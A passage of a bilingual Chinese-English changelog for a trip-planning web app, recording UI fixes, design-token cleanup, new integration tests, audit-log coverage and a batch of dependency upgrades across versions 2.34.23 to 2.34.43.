- 3033/3033 unit + 902/902 API 全綠

### Migration deploy 順序

1. Apply migration 0074 → DB schema 改
2. Backend deploy（新版 read/write junction）
3. Frontend deploy（type + UI 多選）
4. Migration vs backend deploy 中間若有舊 frontend 嘗試送 `day_id` field → 被 ALLOWED_FIELDS 過濾無傷（fail-safe）

## [2.34.43] - 2026-05-29

**Fix — PR43：trip-notes AI button 只在 section 展開後 render（prod audit fix）**

User 指示「AI 生成要展開後才能選」。原本 AI button（行前須知 `一般` / `住宿` + 緊急聯絡 `AI`）即使 section 在 collapsed 狀態也 render，user 想點 chevron 展開時會誤觸發 AI 生成 long-running job。

### Fixed

- `src/pages/TripNotesPage.tsx:429,469` — AI button 加 `isOpen &&` 條件：
  - `isOpen && sec.hasAI && sec.key === 'pretrip'` → 2 個 button（一般 + 住宿）
  - `isOpen && sec.hasAI && sec.key === 'emergency'` → 1 個 button（AI）

### Tests

- `tests/unit/trip-notes-page.test.tsx` 5 個既有 test 更新加 `fireEvent.click(section-head)` 先展開
- 新 test「v2.34.43 — AI button 在 collapsed section 不 render」鎖新行為
- 18/18 trip-notes-page suite + 3033/3033 全綠

### Why

防止 user 誤觸發。AI 生成是 long-running job（3-7 分鐘），accidentally 觸發後 section 進 pending state user 困惑。Progressive disclosure UX：先 expand → 看到 section 內容 → 才能 trigger AI。

## [2.34.42] - 2026-05-29

**Polish — PR42：trip-notes 5 section 編輯模式 actions 改 `.tp-btn` 文字 button（prod audit fix）**

User prod 截圖反應編輯模式右側「✓ + 🗑」32px icon-only button 不明顯，看不到確定/取消。改 form 下方 2 文字 button 對齊 DESIGN.md L534「取消 ghost / 確認 destructive 實心」+ `.tp-btn` family 規範。

### Changed (5 sections × 2 files modify = 5 component edit)

| Section | Before | After |
|---|---|---|
| Pretrip | 右側 column 2 個 32px icon-btn (✓ + 🗑) | form 底下 footer 2 個 `.tp-btn` 文字 button「刪除」`.tp-btn-destructive` + 「完成」`.tp-btn-primary` |
| Lodgings | 同上 | 同上 |
| Reservations | 同上 | 同上 |
| Emergency | 同上 (grid 1fr auto) | grid 1fr + edit-actions footer |
| Flights | 同上 | 同上 |

每 section CSS 加 `.tp-notes-{section}-edit-actions { display: flex; justify-content: flex-end; gap: 8px; margin-top: 12px; }` footer row + `.is-editing` grid 拔右側 actions col。

### Tests

- `tests/unit/trip-notes-edit-actions-text-buttons.test.ts` — 21 source-grep regression：
  - 5 section × 4 assertion: edit-actions CSS class / .tp-btn-primary 完成 / .tp-btn-destructive 刪除 / 不再 render Icon name=check
  - 1 整體: css/tokens.css `.tp-btn` family 仍存

3032/3032 全綠（前 3011 + 21 新）。

### Why

DESIGN.md L1086+ `.tp-btn` family 是 page content button single source of truth（含 primary / secondary / destructive / ghost / block / lg）。trip-notes 編輯模式繞過 token system 用 32px inline icon-only button → 對 user 不明顯，且與其他 page form 風格不一致。Conform 規範。

### Note

testid 完全保留（`{section}-close-edit-{id}` + `{section}-delete-{id}`），既有 E2E + unit test 全 pass。

## [2.34.41] - 2026-05-29

**Test — PR41：invitations/revoke + permissions/[id] integration test (PR35 P2 收尾)**

PR35 doc 最後一個 P2 MEDIUM collab gap。3 endpoint × 12 test 涵蓋 validation / not found / role transitions / audit_log。**完成 PR35 doc 全 P0/P1/P2 follow-up（5 個 PR 全 ship）**。

### Added

- `tests/api/invitations-permissions.integration.test.ts` — 12 個 test：

  **POST /api/invitations/revoke (4 tests)**: 缺 tripId/email → 400 / 找不到 → 404 / 正常 → 200 + audit_log

  **PATCH /api/permissions/:id (5 tests)**: 找不到 → 404 / invalid role → 400 / owner 不可改 → 403 / viewer→member → 200 + audit / no-op 不寫 audit

  **DELETE /api/permissions/:id (3 tests)**: 找不到 → 404 / owner 不可刪 → 403 / 正常 DELETE → 200 + audit snapshot

### PR35 follow-up 完成

| PR | Priority | Status |
|---|---|---|
| PR36 (account/profile) | P0 HIGH | ✓ |
| PR37 (Google APIs) | P0 HIGH | ✓ |
| PR39 (POI find-or-create + entry trip-pois) | P1 | ✓ + DATA_CONFLICT prod bug fix |
| PR40 (trip-notes cross-section) | P1 | ✓ |
| **PR41 (invitations + permissions)** | **P2** | **✓ this PR** |

**PR35 audit plan 100% 完成**。

## [2.34.40] - 2026-05-29

**Test — PR40：trip-notes cross-section dispatch integration test (PR35 P1 gap)**

PR35 doc 標 P1 indirect-tested 的 4 個 section（lodgings/reservations/pretrip/emergency）`/[rowId]` + `/reorder` + parent endpoint，共用 `_shared.ts` 但缺直接 dispatch 驗證。1 個 parametrized test 涵蓋 4 sections × 4 ops = 16 assertions。

### Added

- `tests/api/trip-notes-cross-section-dispatch.integration.test.ts` — parametrized cross-section test：
  - **POST** → row 進對應 table（trip_lodgings / trip_reservations / trip_pretrip_notes / trip_emergency_contacts）
  - **PATCH /[rowId]** → 200 + version 加 1
  - **PATCH /reorder** → 200 + audit_log written（PR26 audit 對齊）
  - **DELETE /[rowId]** → 200 + row 消失

Total 16 tests / 4 sections。

### Why

trip-notes-mutations.integration.test.ts 只 cover flights/* path（透過 `_shared.ts` helpers）。剩 4 section dispatch 是否正確（每個 section file 是否傳對 table name）沒 test。1 parametrized test 補齊 dispatch contract，避免 4 × 4 = 16 個重複 test。

完成 PR35 P0/P1 follow-up 全部（PR36-37 P0 + PR39/40 P1）。剩 PR41 P2 invitations/permissions。

## [2.34.39] - 2026-05-29

**Test + Fix — PR39：POI find-or-create + entry trip-pois integration test (PR35 P1 gap) + 修發現的 DATA_CONFLICT bug**

PR35 doc P1 MEDIUM gap：`pois/find-or-create.ts` 和 `trips/:id/entries/:eid/trip-pois.ts` 兩 endpoint 沒 integration test。寫 test 過程中發現 `trip-pois.ts` 處理 duplicate POI 時 UNIQUE error includes 判斷不匹配 D1 實際格式 → 落到 raw 500，並順手修。

### Added

- `tests/api/poi-find-or-create-trip-pois.integration.test.ts` — 10 個 test：

  **find-or-create.ts (5 tests)**:
  - 缺 name → 400 DATA_VALIDATION
  - 缺 type → 400
  - name trim 空字串 → 400
  - 正常 POST → 200 + id（新建到 pois table）
  - 重複 POST 同 name+type → 同 id（dedup via findOrCreatePoi）

  **trip-pois.ts (5 tests)**:
  - entry id 格式錯（非數字）→ 400
  - stranger 無 write perm → 403
  - 缺 name / type → 400
  - 正常 POST → 201 + result row + `entry_pois_version` 加 1 + audit_log 寫入
  - 重複 POI 同 entry → 409 DATA_CONFLICT（**PR39 修 prod bug 後通過**）

### Fixed (Prod bug discovered by tests)

- `functions/api/trips/[id]/entries/[eid]/trip-pois.ts:110` — D1 SQLITE UNIQUE error 訊息實際格式為「UNIQUE constraint failed: trip_entry_pois.entry_id, trip_entry_pois.poi_id」，中間夾 `trip_entry_pois.` prefix。原 `msg.includes('entry_id, poi_id')` literal 不 match → 落到 `throw err` 變 raw 500。改 `msg.includes('entry_id') && msg.includes('poi_id')` 分開判斷。User 操作體驗：之前重複加 POI 看到 500，現在看到 409 DATA_CONFLICT「此 POI 已存在於該 entry」訊息。

### Why

PR35 doc 評估這兩個是 P1 MEDIUM risk（POI dedup + entry editing core path）。沒 test 等於上述 bug masked 在 prod。

## [2.34.38] - 2026-05-29

**Fix — PR38：Prod audit 3 issue 批次修（HIGH ChatPage prompt leak + 2 LOW polish）**

User 要求 prod login QA 深度 audit → 列清單 → 一次批次修。3 個 real issue 全修 + regression test。

### Fixed

1. **HIGH — ChatPage user message 顯示 raw AI prompt**
   - `src/pages/ChatPage.tsx:168` `displayText` substitution 加 3 個 trip-notes prefix：
     - `[行程筆記-lodging-tips]` → 「已觸發 AI 行程筆記生成（住宿在地建議）」
     - `[行程筆記-tips]` → 「已觸發 AI 行程筆記生成（行前須知）」
     - `[行程筆記-emergency]` → 「已觸發 AI 行程筆記生成（緊急聯絡）」
   - 對齊 v2.31.27 `[AI 健檢]` substitution pattern；之前 user 在 /chat 看到「Schema: \`\`\`json [{ "title": "string", "content": "string", "section": "..." }]\`\`\`」等內部 prompt template

2. **LOW — Explore 卡 rating「★ 探索更多評論」placeholder UX 怪**
   - `src/pages/ExplorePage.tsx:815` 無 rating 不 render ★ element（之前 fallback 字串看似 link 實則無動作）
   - 改 `{typeof poi.rating === 'number' && <div>...</div>}` conditional render

3. **LOW (doc) — EditTripPage 副標題 stale**
   - `src/pages/EditTripPage.tsx:1127` 「修改行程基本設定 + 目的地 + 行程天數」→「修改目的地 + 行程天數」
   - 之前文案承諾「基本設定」但畫面只有後 2 項，誤導 user 找不到 trip name 設定

### Tests

- `tests/unit/chat-trip-notes-prefix-substitution.test.ts` — 7 個 source-grep test 鎖：
  - 3 個 prefix detection
  - 3 個短摘要文字
  - AI 健檢 regression（不能因新 substitution 拔了舊邏輯）
- `tests/unit/explore-page.test.tsx` 更新：
  - rating mock 加 `rating: 4.6` 確保 ★ 真 render
  - 新 test「無 rating → 不 render ★」鎖 v2.34.38 行為
- 3011/3011 全綠 + TS 零錯誤

### Why

Prod audit 流程：login QA → audit list → user 決定 scope → batch fix。對應 user 「登入後先 audit 所有問題 然後再一次修正」指示。Excluded 5 個 false-positive（data quality issue、URL 猜錯、intentional design）。

## [2.34.37] - 2026-05-29

**Test — PR37：Google APIs integration test (PR35 P0 HIGH gaps #6 + #10)**

PR35 doc 標 **P0 HIGH risk** 的 `poi-search.ts` + `route.ts` 兩個 Google API endpoint 原本沒 integration test。一次補 12 個 test 涵蓋 validation / mock dispatch / response shape / source-grep regression。

### Added

- `tests/api/google-apis.integration.test.ts` — 12 個 test：

  **poi-search.ts (8 tests)**:
  - query < 2 字 → 400
  - query > 200 字 → 400 + detail 含 "200"
  - q 缺失 → 400
  - 正常 query → call searchPlaces + 200 + X-Cache=MISS header
  - limit clamp 到 [1, 20]
  - searchPlaces throw → 不額外 catch（handler 假設上游 client 處理）

  **route.ts (4 tests)**:
  - from / to 缺失 → 400 DATA_VALIDATION
  - 正常 coords → call computeRoute + 200 + polyline decode + duration / distance + mode=DRIVE
  - computeRoute throw → 不額外 catch
  - Cache-Control: public, max-age=86400 (24h edge)

  **source-grep regression (2 tests)**:
  - poi-search.ts 仍 import searchPlaces from google-client
  - route.ts 仍 import computeRoute from google-client

### Strategy

`vi.mock('../../src/server/maps/google-client', ...)` 避免實打 Google API（cost + flaky）。Tests 鎖 contract（query validation / mock dispatch / response shape）而非 third-party behavior。

### Why

PR35 doc 評估 `poi-search.ts` ($32/1000) 和 `route.ts` ($5/1000) 是兩個最高 billing impact + accuracy-critical endpoint。沒 test 等於 schema 改 / response 改 / Google API 升級時無 safety net。

## [2.34.36] - 2026-05-29

**Test — PR36：account/profile.ts integration test 補上（PR35 P0 HIGH gap #1）**

PR35 doc 中標 P0 HIGH risk 的 `account/profile.ts`（v2.33.122 PATCH display_name）原本沒 integration test。一次補 9 個 test 涵蓋完整 lifecycle。

### Added

- `tests/api/account-profile.integration.test.ts` — 9 個 test：
  - trim 後寫入 ✓
  - null → clear ✓
  - empty string → clear ✓
  - 50 chars 邊界 OK ✓
  - 51 chars → 400 DATA_VALIDATION + detail 含 "50" ✓
  - 欄位省略 → 400 ✓
  - 非 string 型別（number）→ 400 ✓
  - Response mirror /api/oauth/userinfo shape（camelCase + emailVerified）+ 拒絕 snake_case 出現 ✓
  - audit_log 寫入（tableName='user' + action='update' + diffJson 含 displayName）✓

### Why

`account/profile.ts` 是 v2.33.122 新增 user-facing PATCH endpoint。display_name 有 trim / 50 char cap / null clear 三種 normalization rule，audit_log 寫 user table。沒 test 等於改動只靠 manual QA 抓 regression。

### Note

`AppError` shape：`error.message` 是 generic（i18n-friendly），`error.detail` 是 handler-supplied 具體理由。Test 假設都對齊這 contract。

## [2.34.35] - 2026-05-29

**Docs — PR35：Endpoint test coverage 精準分析（68/96 = 70.8% direct coverage）**

QA loop audit 收尾：產出 96 個 `functions/api/**/*.ts` endpoint 的精準 test 覆蓋率分析。28 untested 分類後實際真 gap 只 11 個（其餘 8 indirect / 9 admin defer）。

### Added

- `docs/perf/endpoint-coverage-v2.34.34.md`：
  - Methodology + grep script
  - 68 tested / 28 untested 完整列表
  - 8 indirect-tested（trip-notes /reorder + /[rowId] 共用 `_shared.ts`）
  - 9 admin endpoints defer rationale
  - 11 real gap 按 risk 排優先級（account/profile / poi-search / route / pois/find-or-create / 等）
  - 5 follow-up PR 建議（PR36-40）含預估 line count

### State

- 70.8% direct coverage（業界 SaaS 平均 60-70%）
- 全 mutation endpoints 都有 audit_log（PR26/27/32）
- 全 trip-notes feature 各 path 都有 unit test 鎖 OCC + permission
- 11 個 real gap 中 P0 (HIGH risk) 是 `account/profile.ts` + `poi-search.ts` + `route.ts`

## [2.34.34] - 2026-05-29

**Docs — PR34：Bundle size baseline 紀錄（PR26-33 後 720.9 KB gzipped）**

QA loop audit 收尾：產出 v2.34.33 prod build bundle 分析做 baseline。Future PR diff 對齊 baseline 抓意外 bloat。

### Added

- `docs/perf/bundle-baseline-v2.34.33.md` — 89 chunks / 720.9 KB gzipped baseline：
  - Top 20 chunks 表（含 lazy-load 標記 + 用途）
  - 4 個 observation：pdf 256KB borderline / TripsListPage 37.7KB first impression / sentry 45.7KB eager / vendor 68.7KB React 19 lean
  - Comparison gate 提案（5% warn / 10% block，script 待實作）

### State after PR26-33 batch

- Total gzipped JS: **720.9 KB**（well below 1MB SPA budget）
- All 89 chunks ≤ 300 KB gate（pdf 256KB borderline）
- TripNotesPage 11.7 KB（PR29 token cleanup 後 lean）
- Bundle gate: ✓ pass

## [2.34.33] - 2026-05-29

**Chore — PR33：24 個 dep minor/patch batch upgrade（6 majors held）**

QA loop audit 發現 30 個 outdated npm packages。一次 batch `npm update` 升 24 個 minor/patch，6 個 major held 之後個別 PR 評估 breaking change。

### Changed

24 minor/patch upgrade（npm update 自動套用 ^semver 內版本）：

| 套件 | 從 | 到 |
|---|---|---|
| @cloudflare/workers-types | 4.20260329.1 | 4.20260529.1 |
| @playwright/test | 1.58.2 | 1.60.0 |
| @sentry/react | 10.45.0 | 10.55.0 |
| @sentry/vite-plugin | 5.1.1 | 5.3.0 |
| @tailwindcss/vite + tailwindcss | 4.2.2 | 4.3.0 |
| @types/google.maps | 3.64.0 | 3.64.1 |
| @types/react | 19.2.14 | 19.2.15 |
| @vitejs/plugin-react | 6.0.1 | 6.0.2 |
| @vitest/runner + @vitest/snapshot + vitest | 4.1.0 | 4.1.7 |
| axe-core | 4.11.3 | 4.11.4 |
| date-fns | 4.2.1 | 4.3.0 |
| miniflare | 4.20260521.0 | 4.20260526.0 |
| nodemailer | 8.0.7 | 8.0.9 |
| oidc-provider | 9.8.2 | 9.8.3 |
| react + react-dom | 19.2.4 | 19.2.6 |
| react-router-dom | 7.13.2 | 7.16.0 |
| vite | 8.0.8 | 8.0.14 |
| vite-plugin-pwa | 1.2.0 | 1.3.0 |
| wrangler | 4.94.0 | 4.95.0 |

### Held (major upgrades 需單獨 PR 評估)

| 套件 | 現 | 最新 | 風險 |
|---|---|---|---|
| concurrently | 9 | 10 | dev tool, low risk |
| dotenv | 16 | 17 | config loading, check `.dev.vars` |
| jsdom | 26 | 29 | 3 major 落差！test env 變化大 |
| marked | 17 | 18 | markdown rendering, ChatPage/HealthCheck reply |
| react-day-picker | 9 | 10 | TripDatePicker / TripTimePicker 視覺改 |
| typescript | 5 | 6 | 全 codebase 影響 |

### Test verification

- `npm test` 3003/3003 全綠
- `npm run test:api` 843/843 全綠
- `npx tsc --noEmit` 零錯誤
- `npx tsc --noEmit -p tsconfig.functions.json` 零錯誤
- npm audit: 0 vulnerabilities

### Why

維持 dep 新鮮度避免長期累積技術債。Minor/patch 通常 backward-compat 安全。Major 跳級 hold 防 hidden breaking change。

## [2.34.32] - 2026-05-29

**Audit log — PR32：4 個 mutation endpoint 補 logAudit（trip mutation 覆蓋率收尾）**

QA loop audit 發現 7 個 trip mutation endpoint 沒 logAudit 對齊 entries/segments/trip-notes 既有 pattern。Filter 後實際 4 個高價值：

### Added

| Endpoint | action | recordId | diffJson |
|---|---|---|---|
| `POST /api/trips/:id/days` | `insert` | newDayId | `{day_num, date, day_of_week}` |
| `POST /api/trips/:id/days/shift` | `update` | `null` | `{op:'shift', deltaDays, daysShifted, oldStartDate, newStartDate, newEndDate}` |
| `POST /api/trips/:id/recompute-travel` | `update` | `null` | `{op:'recompute-travel', daysProcessed, pairsComputed, pairsSkipped*, sourceBreakdown, modeBreakdown}` |
| `POST /api/pois/:id/enrich` | `update` | poiId | `{op:'enrich', placeId, status, statusReason, hasRating, hasCoords}` |

### Skipped (with rationale)

- `reports.ts` — `error_reports` table 本身就是 forensics audit
- `health-check.ts` / `notes/[type]/generate.ts` — trigger 僅 trip_requests INSERT，AI 完成的實際 INSERT 已在 PR26/27 audit
- OAuth `login.ts` / `verify.ts` / `signup.ts` / `token.ts` / `callback/google.ts` — 用獨立 `logAuthAudit` (auth_audit table)，無 trip 上下文
- `dev/apps.ts` / `account/connected-apps/[client_id].ts` — 開發者 OAuth app 管理，無 trip 上下文
- 7 個 internal helper file (`_*.ts`) — 不是 endpoint

### Tests

- `tests/api/audit-log-pr32.integration.test.ts` — 4 個 assertion：
  - days POST insert audit + recordId
  - shift +3d audit + op:shift summary
  - shift delta=0 早 return 不寫 audit
  - source-grep 4 檔都 import + call logAudit

843/843 全綠（前 839 + 4 新）。

### Why

PR26/27 trip-notes audit 的 follow-up：補齊 trip-scoped mutation 全 write path audit 覆蓋率。Forensics 重建時間軸（user 改了哪些 day / 改了哪些 segment / refresh 了哪些 POI）有 audit_log 才追得到。

## [2.34.31] - 2026-05-29

**Polish — PR31：repo-wide font-size token cleanup（71/72 處 hardcoded → DESIGN.md token）**

QA loop repo-wide audit 發現 72 處 hardcoded font-size 跨 27 個檔案。一次批次 sed + 人工判斷對齊 DESIGN.md token system。

### Changed

對應 token map：
| 原值 | Token | 用途 |
|---|---|---|
| 9px | `--font-size-eyebrow` (10px) | 微型 label / chip caret |
| 12px | `--font-size-caption` | muted secondary |
| 13px | 分歧 | muted hint→caption；CTA/UI text→footnote |
| 14px | `--font-size-footnote` | sub / button / placeholder |
| 15px | `--font-size-subheadline` | row title / input |
| 16px | `--font-size-body` | body / mobile input zoom 防 |
| 18px | `--font-size-headline` (17px，1px drift) | section title / auth form title |
| 20px | `--font-size-title3` | section hero |
| 22px | `--font-size-title2` | flight number |
| 24px | `--font-size-title2` (22px，2px drift) | hero approximation |
| 26px | `--font-size-title` (28px，2px drift) | brand 800-weight 標題 |
| 28px | `--font-size-title` | exact match |
| 38px / 42px | `--font-size-large-title` (34px) | auth brand hero "Tripline" |

涵蓋 27 個檔案：18 個 `src/pages/`、9 個 `src/components/`。

### Exception (1 處)

- `src/components/trip/StopLightbox.tsx:89` `.tp-lightbox-photo .icon { font-size: 36px }` — 36px 是裝飾 icon size 非 text；介於 large-title (34) 與 title (28) 之間用 token 都不對。Inline comment 標 v2.34.31 exception。

### Results

- 72 處 hardcoded → 1 處 intentional exception（98.6% 收斂）
- 3003/3003 全綠
- npx tsc 零錯誤

### Why

PR29 / PR30 trip-notes + sidebar token 化的 follow-up。Repo-wide 一次掃乾淨避免之後 PR review 還在處理零散 drift。

## [2.34.30] - 2026-05-29

**Polish — DesktopSidebar PR30：sidebar dark accent token 化 + 7 font-size 對齊 DESIGN.md**

QA loop repo-wide audit 發現 DesktopSidebar 是最大 token drift（8 hex literals + 7 hardcoded font-size + 4 rgba()）。Foundation PR：tokens.css 新增 sidebar dark accent token，DesktopSidebar 整檔 token 化。

### Added (css/tokens.css)

7 個新 sidebar token（DESIGN.md H6 exception，deep-cocoa surface 兩 mode 固定）：
- `--color-sidebar-bg` light=`#2A1F18`, body.dark override=`#0F0B08`
- `--color-sidebar-fg` warm cream `#FFFBF5`（brand title / account name / nav hover）
- `--color-sidebar-fg-muted` `rgba(255, 251, 245, 0.78)`（inactive nav / chip）
- `--color-sidebar-fg-hover` `rgba(255, 251, 245, 0.06)`（hover background）
- `--color-sidebar-fg-faint` `rgba(255, 251, 245, 0.12)`（border + loading skel）
- `--color-sidebar-fg-skel-secondary` `rgba(255, 251, 245, 0.09)`（skel 次要 line）
- `--color-sidebar-fg-skel-faint` `rgba(255, 251, 245, 0.14)`（skel 主要 line）

### Changed (src/components/shell/DesktopSidebar.tsx)

- 8 hex literals (`#2A1F18` / `#0F0B08` / `#FFFBF5`) → token references
- 4 rgba alpha 變體 → 對應 token
- 7 hardcoded font-size → DESIGN.md token：
  - brand 20px → `--font-size-title3`
  - nav-item / new-trip-btn / user-chip / avatar / account-card-name 14/13px → `--font-size-footnote`
- body.dark .tp-sidebar override 從 component CSS 搬到 tokens.css（`body.dark { --color-sidebar-bg: #0F0B08; }`）— component 不再 duplicate dark mode 邏輯

### Tests

- `tests/unit/desktop-sidebar-visual.test.tsx` 2 個 source-grep assertion 改驗 token reference 而非 hex（保 regression）
- 3003/3003 全綠

### Why

PR29 trip-notes token 化的 follow-up：DesktopSidebar 是 repo-wide font-size 最大 drift 檔案（7 處）+ 4 hex literals。Token 化後 dark mode override 只在 tokens.css 一個地方維護（過去 component 也定義 body.dark rule 重複）。

## [2.34.29] - 2026-05-29

**Polish — 行程筆記 PR29：18 處 hardcoded font-size 全 DESIGN.md token 化**

QA loop UI audit 發現 trip-notes feature 6 個檔案（1 page + 5 section）共 18 處寫 hardcoded font-size px，違反 DESIGN.md token system。一次批次改全部，新增 source-grep regression test 鎖未來 drift。

### Changed

| 檔案 / 行 | 原值 | 新 token |
|---|---|---|
| TripNotesPage:97 | 20px | `var(--font-size-title3)` |
| TripNotesPage:98 | 14px | `var(--font-size-footnote)` |
| TripNotesPage:147 | 17px | `var(--font-size-headline)` |
| TripNotesPage:148 | 13px | `var(--font-size-caption)` (section meta muted secondary) |
| TripNotesPage:159 | 13px | `var(--font-size-footnote)` (AI button) |
| TripNotesPage:185 | 14px | `var(--font-size-footnote)` |
| FlightsSection:100 | 22px | `var(--font-size-title2)` (flight number 大顯示) |
| FlightsSection:149 / 184 | 15 / 14px | subheadline / footnote |
| EmergencySection:92 / 110 / 143 | 15 / 13 / 15px | subheadline / footnote (phone btn) / subheadline |
| LodgingsSection:71 / 114 | 15 / 15px | subheadline / subheadline |
| PretripSection:65 / 110 | 15 / 15px | subheadline / subheadline |
| ReservationsSection:86 / 112 | 15 / 15px | subheadline / subheadline |

13px 分歧處理（DESIGN.md 沒 13px token）：
- `section-meta` (TripNotesPage:148, muted secondary) → 降 `--font-size-caption` (12px)
- AI button + phone button (主要 CTA) → 升 `--font-size-footnote` (14px)
- 不同層級語意對齊，避免單一規則犧牲訊息層次

### Added

- `tests/unit/trip-notes-token-compliance.test.ts` — 9 個 source-grep regression test：
  - 6 個檔案每個 1 test 鎖「零 hardcoded font-size px」
  - 1 test 鎖 TripNotesPage 用 4 個 token
  - 1 test 鎖 FlightsSection 用 title2
  - 1 test 鎖 5 section 都用 subheadline

### Why

DESIGN.md token system 是設計系統 source of truth。Hardcoded px 在 dark mode / responsive scale / future theme 變動時不會跟著走，造成視覺破版。Source-grep regression test 確保未來不會 drift 回去。

## [2.34.28] - 2026-05-29

**Test cleanup — 一次修 master CI 6 個 stale failure + 2 個 unhandled rejection**

QA loop 全 audit 發現 master CI 一直紅是 6 個 stale test 沒對齊 code 改動 + 2 個 PoiFavoritesPage 測試 unhandled rejection 雜訊。一次批次修讓 master CI 變綠，後續 PR 不再被 pre-existing failure 干擾 false-red signal。

### Fixed

- `tests/unit/alert-helper.test.ts` 4 個 stale test 對齊 v2.33.134 改動：
  - 2 個 `warns when TELEGRAM_*_TOKEN/CHAT_ID missing` → 改 `errorSpy`（v2.33.134 把 console.warn 提到 console.error，因為 wrangler tail 預設 filter warn）
  - `fetch rejects (network down)` → 改 regex `/Telegram fetch failed/` + object shape（v2.33.134 訊息「alert failed」→「fetch failed」+ 改 object）
  - `Telegram API non-2xx` → 改 `expect.objectContaining({status, body})`（v2.33.134 多 arg → object）
- `tests/unit/explore-page.test.tsx` `TitleBar 收藏 ghost action` test → 改 negative regression（v2.33.140 故意拔 ExplorePage 收藏 action 因為 back ← 已回 /favorites 是重複入口）
- `tests/unit/v2_31_90-titlebar-action-icon-only.test.ts` `ExplorePage + PoiFavoritesPage 既有 title` → 改 PoiFavoritesPage only（v2.33.140 不對稱：ExplorePage 拔，PoiFavoritesPage 留）
- `tests/unit/api-client-429-retry.test.ts` 2 個 test 改用 `const expectation = expect(...).rejects.toThrow()` pattern 一開始就 attach catch handler，避免 `Unhandled Rejection: 操作太頻繁` + `連線逾時` 測試輸出雜訊

### Why

CI 假紅 → PR review 時無法判斷是 PR 引入新 regression 或既存問題；2 個 unhandled rejection 在測試輸出中刷雜訊，遮蔽真實錯誤訊號。

### Results

- 2994/2994 全綠（從 2988/2994）
- 0 unhandled rejection（從 2）
- Master CI 預期變綠，後續 PR review 訊號乾淨

## [2.34.27] - 2026-05-29

**Audit log — 行程筆記 PR27：AI generation hook 補 audit_log integration**

PR26 補完 user mutation 4 個 helper 後，發現 AI generation completion hook（`applyNotesGenerationCompletion`）在 `trip_pretrip_notes` / `trip_emergency_contacts` 直接 INSERT 完全沒 audit_log。Prod user 看到 AI 生成的「住宿在地建議」「緊急聯絡 entry」時 audit_log 沒記錄是誰觸發的，事後 forensics 抓不到 trigger 路徑。

### Added

- `functions/api/requests/[id]/index.ts:applyNotesGenerationCompletion` 在 2 個 AI INSERT 點加 `logAudit()`：
  - `INSERT INTO trip_pretrip_notes` 改 `RETURNING *` 拿 row + `logAudit` action='insert' + requestId 對齊原 PR10 linkage
  - `INSERT INTO trip_emergency_contacts` 同上
- `aiActor` derive：`submitted_by` 存在 → `ai:<email>`（標明 AI 動作的觸發人）；NULL → `system:ai` fallback。前綴 `ai:` 讓 audit_log query 容易分辨「user 自己手動 vs AI 代寫」

### Tests

- `tests/api/trip-notes-completion-hook.integration.test.ts` +4 audit assertion：
  - lodging-tips insert → action='insert' + changedBy=`ai:owner@hook.test` + recordId 正確 + diffJson 含 row 資料
  - emergency insert → 多 row 每 row 一筆 audit_log
  - submitted_by NULL → changedBy='system:ai' fallback
  - failed status → 不寫 audit_log（沒 INSERT 就沒記錄，避免雜訊）
- 11/11 全過

### Why

合規 / forensics：v2.34.27 後 audit_log 可重建「誰觸發 AI → AI 寫了什麼 row」的完整時間軸（用 requestId 串 linkage）。對應 PR26 補 user mutation；這兩 PR 完成 trip-notes 全 write path audit 覆蓋率。

## [2.34.26] - 2026-05-29

**Audit log — 行程筆記 PR26：trip-notes mutations 補 audit_log integration**

QA loop dev round 發現安全/合規 gap：trip-notes 5 個 table 的 POST/PATCH/DELETE/reorder 共 20 個 endpoint 完全沒 call `logAudit()`，其他 mutation endpoint（entries / segments / days）都有。User 在 prod 改 lodging / flight / emergency contact 時 audit_log table 完全沒留下記錄，事後 incident 無法重建時間軸。

### Added

- `functions/api/trips/[id]/notes/_shared.ts` import `logAudit` + `computeDiff` from `_audit.ts`，4 個 helper 全補 audit：
  - `createNotesRow` → action='insert' + 全 row snapshot
  - `updateNotesRow` → action='update' + `computeDiff(oldRow, newFields)` 細粒度欄位變化
  - `deleteNotesRow` → action='delete' + 全 oldRow snapshot 供 forensics 重建
  - `reorderNotesRows` → action='update' + recordId=null + 摘要 `{op:'reorder', items}`（bulk 不寫 per-row 噪音）

### Changed

- `updateNotesRow` 從只 SELECT trip_id 改 SELECT *（拿 oldRow 給 computeDiff 用），多 1 個欄位但 trip-notes 表都很小可接受
- `deleteNotesRow` 同上，刪除前先抓 oldRow 留 snapshot

### Tests

- `tests/api/trip-notes-mutations.integration.test.ts` +5 audit assertion：insert / update with diff / delete with snapshot / reorder summary + recordId=null / cross-table coverage (pretrip / emergency / reservations)。27/27 全過。

### Why

合規 / forensics：trip-notes 含 PII（航班 confirmation code / 飯店地址 / 緊急聯絡電話）與行程隱私資料，沒 audit_log 等於沒留證。對齊 `functions/api/trips/[id]/entries/[eid].ts:198` 既有 pattern。

## [2.34.25] - 2026-05-29

**Docs — ARCHITECTURE.md 加 Trip Notes section（schema + AI generation flow）**

QA loop dev round 發現 ARCHITECTURE.md 完全沒提 trip-notes feature。新加完整 section 描述 6 table schema + AI generation 3 prompts + CR-7/CR-8 linkage pattern + tests coverage。Future engineers 不用 grep design doc 也能理解。

### Added

- `ARCHITECTURE.md` 加 `### Trip Notes (v2.34.0+)` 章節：
  - 6 table schema overview (5 data + 1 linkage)
  - AI generation 3 prompt prefixes mapping
  - Trigger flow (POST /generate → INSERT linkage → Mac mini → PATCH hook → applyNotesGenerationCompletion)
  - Frontend page + component structure
  - Tests stats (137 tests trip-notes-related)

## [2.34.24] - 2026-05-29

**Polish — 行程筆記 PR24：「✦ 住宿」AI button empty-lodgings guard**

QA loop dev round 發現 UX gap：lodging-tips prompt 依賴 trip 飯店資料（Claude 讀 trip lodgings 生成 hotel-specific 建議），但 PR22 button 沒 guard 0-lodging 情況。User 在沒填 lodging 時 click 會觸發 AI 但 Claude 生不出有意義內容（沒原料）。

### Changed

- `src/pages/TripNotesPage.tsx` 「✦ 住宿」button：
  - `disabled={counts.lodgings === 0}` — 0 lodging 時 disabled
  - `title` 顯「需要先填寫住宿才能 AI 生成在地建議」(hover hint)
  - Click handler 加 guard — 0 lodging 時 showToast info「請先填寫住宿 section」
  - 「✦ 一般」button (tips) 不受影響，任何狀態都可觸發

### Tests

- 2 條 regression test in `tests/unit/trip-notes-page.test.tsx`：
  - `0 lodgings → 住宿 button disabled + 一般 button enabled`
  - `≥1 lodging → 住宿 button enabled + title 改「基於行程飯店」`
- trip-notes-page.test.tsx: 15 → 17 tests

## [2.34.23] - 2026-05-29

**Test — 行程筆記 PR23：PR22 lodging-tips button regression test (2 條)**

PR22 加 lodging-tips UI trigger 後立刻補 regression test 鎖住未來變動。

### Added

